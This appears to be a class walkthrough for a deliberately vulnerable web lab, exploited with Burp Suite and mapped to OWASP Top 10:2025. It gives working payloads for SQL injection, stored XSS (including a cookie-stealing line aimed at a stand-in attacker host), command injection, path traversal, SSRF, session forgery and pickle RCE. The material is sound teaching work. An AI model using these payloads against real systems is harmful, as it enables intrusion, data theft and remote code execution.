# Web Hacking Lab — Burp Suite Walkthrough

Deliberately vulnerable lab for the web-application modules. Use it only against your own
instance on the trusted LAN or the class tunnel. Base host below is `127.0.0.1:5000`;
substitute the instructor's LAN IP or the `*.trycloudflare.com` URL.

> **DANGER:** `/tools/ping` and `/preferences` are **real RCE**. Run the lab in Docker or
> a disposable VM (see README). Never expose the host shell to the internet.

## Accounts

| username | password | role | portal |
|---|---|---|---|
| `100001` | `Password123!` | student | portal-a |
| `100002` | `Password123!` | student | portal-b |
| `alice` | `Password123!` | student | portal-a |
| `bob` | `Password123!` | student | portal-b |
| `admin` | `Adm1nPass!` | admin | portal-a |
| `demo` | `123456` | student | portal-a |

`100001` / `100002` pass the browser's 6-digit rule. The others require bypassing the
client-side check (VULN 1).

## Pages added for this lab

| Page | Endpoint | Feature |
|---|---|---|
| Dashboard | `/dashboard` | portal home + Student Tools |
| Notes | `/notes` | per-portal discussion (stored XSS) |
| Materials | `/materials?file=` | course files / link preview (LFI/RFI) |
| Diagnostics | `/tools/ping` | ping a host (command injection) |
| Link Preview | `/tools/fetch` | fetch a URL (SSRF) |
| Preferences | `/preferences` | theme/layout cookie (deserialization) |

`templates/login.html` is unchanged and still contains the `# VULN A–E` comments.

---

## Burp setup

1. **Proxy → Options**: listener `127.0.0.1:8080`.
2. Point the browser at the proxy (FoxyProxy or manual), then visit `http://burp` and
   install the CA cert (needed for the HTTPS tunnel URL; skip for local `http://`).
3. **Proxy → Intercept** → **Intercept is on**, submit the login form once, then turn
   **Intercept off**.
4. **Proxy → HTTP history** → find `POST /verifylogin` → right-click →
   **Send to Repeater** (`Ctrl+R`).
5. In Repeater use the **Params** tab to edit values (it URL-encodes quotes/spaces), or
   edit raw and press `Ctrl+U`. `Content-Length` updates automatically.

Login request skeleton:

```http
POST /verifylogin HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: application/x-www-form-urlencoded

username=100001&password=Password123!&redirect=&cid=&csrf=&submit=Login
```

### Working with authenticated pages

- After a successful `302`, Burp's cookie jar keeps the `session` cookie from
  `Set-Cookie`. Enable **Follow redirects**, or change the Repeater tab to
  `GET /dashboard` and send.
- To open `/notes`, `/materials`, `/tools/ping`, `/tools/fetch`, `/preferences`, reuse
  the same Repeater tab (cookies persist) or right-click the page in HTTP history →
  **Send to Repeater**.
- To copy a session by hand: from an authenticated request copy
  `Cookie: session=...` and paste it into the new request.

---

## OWASP Top 10:2025

1. **A01 Broken Access Control** (now includes SSRF and CSRF)
2. **A02 Security Misconfiguration**
3. **A03 Software Supply Chain Failures**
4. **A04 Cryptographic Failures**
5. **A05 Injection**
6. **A06 Insecure Design**
7. **A07 Authentication Failures**
8. **A08 Software or Data Integrity Failures**
9. **A09 Security Logging & Alerting Failures**
10. **A10 Mishandling of Exceptional Conditions**

Key changes vs 2021: SSRF folded into A01; A03 is now the broader supply-chain
category; A09 renamed to include alerting; A10 is new (error handling / fail-open).

## Summary — mapped to OWASP Top 10:2025

| # | Vulnerability | OWASP 2025 | CWE | Endpoint / param |
|---|---|---|---|---|
| 1 | Client-side-only username validation | A06 Insecure Design | CWE-602 | `/verifylogin` `username` |
| 2 | Open redirect | A01 Broken Access Control | CWE-601 | `/verifylogin` `redirect` |
| 3 | SQL injection (auth bypass + exfil) | A05 Injection | CWE-89 | `/verifylogin` `username`/`password` |
| 4 | CSRF token not validated | A01 Broken Access Control | CWE-352 | `/verifylogin` `csrf` |
| 5 | Tenant switch without membership check | A01 Broken Access Control | CWE-639 | `/verifylogin` `cid` |
| 6 | Test credentials leaked in HTML | A02 Security Misconfiguration | CWE-615 | `/login` source |
| 7 | Plaintext passwords | A04 Cryptographic Failures | CWE-256 | DB |
| 8 | Hardcoded `SECRET_KEY` → cookie forgery | A04 Cryptographic Failures | CWE-798 | `app.py:20` |
| 9 | No rate limiting / lockout | A07 Authentication Failures | CWE-307 | `/verifylogin` |
| 10 | No HTTPS on LAN | A04 Cryptographic Failures | CWE-319 | transport |
| 11 | CDN scripts without SRI | A03 Software Supply Chain Failures | CWE-353 | `/login` |
| 12 | Missing security headers (clickjacking) | A02 Security Misconfiguration | CWE-1021 | all responses |
| 13 | Stored XSS | A05 Injection | CWE-79 | `/notes` `body` |
| 14 | Path traversal / LFI / RFI | A01 / A05 | CWE-22 / CWE-98 | `/materials` `file` |
| 15 | OS command injection | A05 Injection | CWE-78 | `/tools/ping` `host` |
| 16 | SSRF | A01 Broken Access Control | CWE-918 | `/tools/fetch` `url` |
| 17 | Insecure deserialization | A08 Software or Data Integrity Failures | CWE-502 | `prefs` cookie |

Secondary (not separate exercises): **A09** no security logging/alerting; **A10** verbose
exceptions in `/materials`, `/tools/ping`, `/tools/fetch` leak paths and error details
(CWE-209).

---

## 1. Client-side-only validation (A06)

Rule exists only in `templates/login.html:106-117` (jQuery Validate); the server does no
check (`app.py:81`).

**Repeater:** Params tab → `username` = `alice` (5 chars), `password` = `Password123!`.
Send.

Expected: `302 Location: /dashboard` — no `400`.

**In-browser:** DevTools console on the login page:

```js
document.getElementById("loginForm").submit();
```

Impact: the 6-digit rule is cosmetic; odd input reaches the SQL sink.

---

## 2. Open redirect (A01)

Sink: `app.py:103-104` — `redirect(request.form.get("redirect") or "/dashboard")`, no
allowlist.

**Repeater:** `redirect` = `https://example.com`, valid creds. Send.

Expected:

```http
HTTP/1.1 302 FOUND
Location: https://example.com
```

Also try `//example.com`, `/\example.com`.

Impact: post-login phishing / token theft.

---

## 3. SQL injection (A05)

Sink: `app.py:81-83` — concatenated query.

**Repeater → Params tab:**

- `username` = `admin' --`
- `password` = `x`

Raw equivalent:

```http
username=admin%27+--&password=x&redirect=&cid=&csrf=&submit=Login
```

Expected: `302 /dashboard`; then `GET /dashboard` → `Welcome, admin`.

Other payloads:

| Goal | `username` value |
|---|---|
| First row / alice | `' OR '1'='1' --` |
| Exfil admin password via dashboard | `' UNION SELECT 1, password_hash, 'x', 'student', 1 FROM users WHERE username='admin' --` |
| Enumerate tables | `' UNION SELECT 1, name, 'x', 'student', 1 FROM sqlite_master --` |

For UNION, after login send `GET /dashboard`; the "Welcome, …" line prints the extracted
column (e.g. `Welcome, Adm1nPass!`).

Impact: complete auth bypass + DB read.

---

## 4. CSRF token not validated (A01)

`app.py:99-100` never reads `csrf`; the token in `login.html:26-52` is client-generated and
stored in a JS-readable cookie, so it is not a real defense.

**Repeater:** remove the `csrf` parameter (Params → select → **Remove**):

```http
username=100001&password=Password123!&redirect=&cid=&submit=Login
```

Expected: `302 /dashboard`.

**Cross-site PoC:** HTTP history → right-click `POST /verifylogin` →
**Engagement tools → Generate CSRF PoC** (Burp Pro), or use:

```html
<form action="http://<lab-host>:5000/verifylogin" method="POST" id="f">
  <input name="username" value="100001">
  <input name="password" value="Password123!">
  <input name="cid" value="2">
  <input name="redirect" value="/dashboard">
</form>
<script>document.getElementById("f").submit()</script>
```

Impact: login CSRF and forced tenant switch.

---

## 5. Tenant switch / IDOR (A01)

Sink: `app.py:95-97` — `session["portal_id"] = cid` with no membership check.

**Repeater:** valid creds + `cid=2`:

```http
username=100001&password=Password123!&redirect=&cid=2&csrf=&submit=Login
```

Expected: `302 /dashboard`; `GET /dashboard` shows `Portal: portal-b` even though
`100001` belongs to portal-a. Repeat with `cid=1`, `cid=999`.

This also controls which portal's `/notes` you see (combine with VULN 13).

Impact: tenant isolation bypass.

---

## 6. Leaked test credentials (A02)

**Proxy → HTTP history** → `GET /login` → **Response** tab (or browser View Source),
near the bottom:

```html
<!-- TODO before prod: remove test account demo / demo / 123456 -->
```

**Repeater:** `username=demo&password=123456&...` → `302 /dashboard`.

---

## 7. Plaintext passwords (A04)

Not a Burp step. From the lab folder:

```bash
sqlite3 lab.db "SELECT username,password_hash,role,portal_id FROM users;"
```

Impact: any DB leak exposes all passwords.

---

## 8. Hardcoded SECRET_KEY → session forgery (A04)

Flask cookies are signed with `app.secret_key` (`app.py:20`). You can also get the key via
LFI (`/materials?file=../app.py`, VULN 14). Forge an admin cookie:

```bash
pip install flask-unsign
flask-unsign --sign \
  --cookie "{'username':'admin','role':'admin','portal_id':1}" \
  --secret 'lab-only-not-a-real-secret'
```

**Repeater:**

```http
GET /dashboard HTTP/1.1
Host: 127.0.0.1:5000
Cookie: session=<PASTE_FORGED_COOKIE>
```

Send → `Welcome, admin` with no login.

Impact: full auth bypass / impersonation.

---

## 9. No rate limiting (A07) — Intruder

1. Right-click the login request → **Send to Intruder**.
2. **Positions** → **Clear §** → select only the `password` value → **Add §**.
3. **Payloads** → Simple list → paste a short list or load `rockyou.txt`.
4. **Resource Pool** → 1 thread.
5. **Start attack**.

Expected: every attempt is `401`, no `429`, no lockout.

Impact: unlimited online brute force.

---

## 10. No HTTPS on LAN (A04)

Browsing `http://<instructor-ip>:5000` in Burp shows the `session` cookie with
`HttpOnly` but **no `Secure`**, and all traffic in cleartext. (The Cloudflare URL is
HTTPS to the edge; the LAN leg is still HTTP.)

---

## 11. CDN without SRI (A03)

`GET /login` response:

```html
<script src="https://code.jquery.com/jquery-3.5.1.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/jquery-validation@1.19.5/dist/jquery.validate.min.js"></script>
```

No `integrity=` / `crossorigin=` → supply-chain risk.

---

## 12. Missing security headers / clickjacking (A02)

`GET /login` response has no `Content-Security-Policy`, `X-Frame-Options`,
`X-Content-Type-Options`, or `Referrer-Policy`, and leaks `Server: Werkzeug/3.1.8`.
Frame it:

```html
<iframe src="http://<lab-host>:5000/login" style="width:400px;height:500px"></iframe>
```

---

## 13. Stored XSS (`/notes`, A05)

Notes are stored in SQLite and rendered with `|safe` (`templates/notes.html`); the insert
is at `app.py:137-141`.

**Repeater:** log in, then send:

```http
POST /notes HTTP/1.1
Host: 127.0.0.1:5000
Content-Type: application/x-www-form-urlencoded

body=<script>alert(document.domain)</script>
```

Then `GET /notes` in the same tab → the script is returned unescaped and runs in every
student's browser in that portal.

Payloads:

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<script>fetch('/logout')</script>
<script>document.location='https://attacker/?c='+document.cookie</script>
```

Notes are scoped by `portal_id`, so combine with VULN 5 (`cid=2`) to read another
tenant's notes. (`lab_csrf` is JS-readable; the session cookie is HttpOnly.)

---

## 14. Path traversal / LFI / RFI (`/materials`, A01/A05)

Sink: `app.py:174` — `os.path.join(MATERIALS_DIR, name)` with no normalization; HTTP(S)
values go to `urlopen()` (`app.py:164`).

**Repeater:** `GET /materials?file=...`

| Payload | Result |
|---|---|
| `flag_lfi.txt` | `LAB{lfi_path_traversal_9f3a}` |
| `../app.py` | source incl. `SECRET_KEY` |
| `../../../../etc/passwd` | system users |
| `/etc/passwd` | absolute path read |
| `api_keys.txt` | fake API secrets |
| `http://127.0.0.1:5001/flag` | `LAB{rfi_remote_include}` (RFI) |

If Burp normalizes `../`, URL-encode it as `%2e%2e%2f`.

---

## 15. OS command injection (`/tools/ping`, A05)

Sink: `app.py:196` — `subprocess.run("ping -c 1 " + host, shell=True, ...)`.

**Repeater:** `POST /tools/ping`, `Content-Type: application/x-www-form-urlencoded`:

```http
host=127.0.0.1
host=127.0.0.1; id
host=127.0.0.1; cat labfiles/flag_cmd.txt
host=127.0.0.1; cat /etc/passwd
host=127.0.0.1 | whoami
```

Expected: normal ping output for the first; command output for the rest
(`LAB{command_injection_c1d2}`).

> Real RCE. Use the Docker setup.

---

## 16. SSRF (`/tools/fetch`, A01)

Sink: `app.py:226` — `urllib.request.urlopen(url, timeout=5)`, no allowlist.

**Repeater:** `POST /tools/fetch`:

```http
url=http://127.0.0.1:5001/metadata
url=http://127.0.0.1:5001/admin
url=http://127.0.0.1:5001/flag
```

Expected: internal JSON with fake AWS keys and `LAB{ssrf_internal_metadata}`,
`LAB{ssrf_internal_admin}`, `LAB{rfi_remote_include}`.

The internal service binds `127.0.0.1:5001` and is **not** exposed by the tunnel, so it
is only reachable through the SSRF.

---

## 17. Insecure deserialization (`/preferences`, A08)

Saving preferences sets a base64 `pickle` in the `prefs` cookie (not HttpOnly). Sink:
`app.py:261` — `pickle.loads(base64.b64decode(raw))`.

Generate a payload:

```bash
python3 exploits/pickle_gen.py "id; cat labfiles/flag_pickle.txt"
```

**Repeater:** send a `GET /preferences` with both cookies:

```http
GET /preferences HTTP/1.1
Host: 127.0.0.1:5000
Cookie: session=<your session>; prefs=<base64 payload>
```

Expected: the page shows
`Loaded preferences: b'uid=...\nLAB{insecure_deserialization_7b1e}'`.

You can also edit the `prefs` cookie directly in the browser DevTools and reload
`/preferences`.

> Real RCE. Use the Docker setup.

---

## Flags

| Exercise | Flag |
|---|---|
| LFI / traversal | `LAB{lfi_path_traversal_9f3a}` |
| RFI | `LAB{rfi_remote_include}` |
| Command injection | `LAB{command_injection_c1d2}` |
| SSRF (metadata) | `LAB{ssrf_internal_metadata}` |
| SSRF (admin API) | `LAB{ssrf_internal_admin}` |
| Insecure deserialization | `LAB{insecure_deserialization_7b1e}` |

XSS has no flag — prove it with `alert(document.domain)` or by exfiltrating
`document.cookie` (`lab_csrf`) to a listener.

---

## Repeater cheat-sheet

| # | Request | Edit | Value | Expected |
|---|---|---|---|---|
| 1 | `POST /verifylogin` | `username` | `alice` | `302` |
| 2 | `POST /verifylogin` | `redirect` | `https://example.com` | `302` to example.com |
| 3 | `POST /verifylogin` | `username` / `password` | `admin' --` / `x` | `302`, admin session |
| 4 | `POST /verifylogin` | `csrf` | remove it | `302` |
| 5 | `POST /verifylogin` | `cid` | `2` | dashboard portal-b |
| 6 | `GET /login` | — | view source | demo creds comment |
| 8 | `GET /dashboard` | `Cookie` | forged session | `Welcome, admin` |
| 9 | Intruder `POST /verifylogin` | `password` | wordlist | all `401`, no lockout |
| 13 | `POST /notes` | `body` | `<script>alert(1)</script>` | stored XSS on `GET /notes` |
| 14 | `GET /materials` | `file` | `../app.py` | source / `SECRET_KEY` |
| 15 | `POST /tools/ping` | `host` | `127.0.0.1; id` | `uid=...` |
| 16 | `POST /tools/fetch` | `url` | `http://127.0.0.1:5001/metadata` | internal JSON + flag |
| 17 | `GET /preferences` | `Cookie` | `prefs=<pickle>` | RCE output |

---

## Suggested class flow

1. Log in as `100001`, turn Intercept off, explore the dashboard.
2. VULN 1–5 on `/verifylogin` (Repeater).
3. VULN 13 on `/notes` (stored XSS, chain with VULN 5).
4. VULN 14 on `/materials` (read `../app.py`), then VULN 8 with the leaked key.
5. VULN 15 on `/tools/ping` (command injection).
6. VULN 16 on `/tools/fetch` (SSRF to `127.0.0.1:5001`).
7. VULN 17 on `/preferences` (pickle RCE).
8. Report: request, handler, missing check, impact (see `AGENTS.md` proof standard).
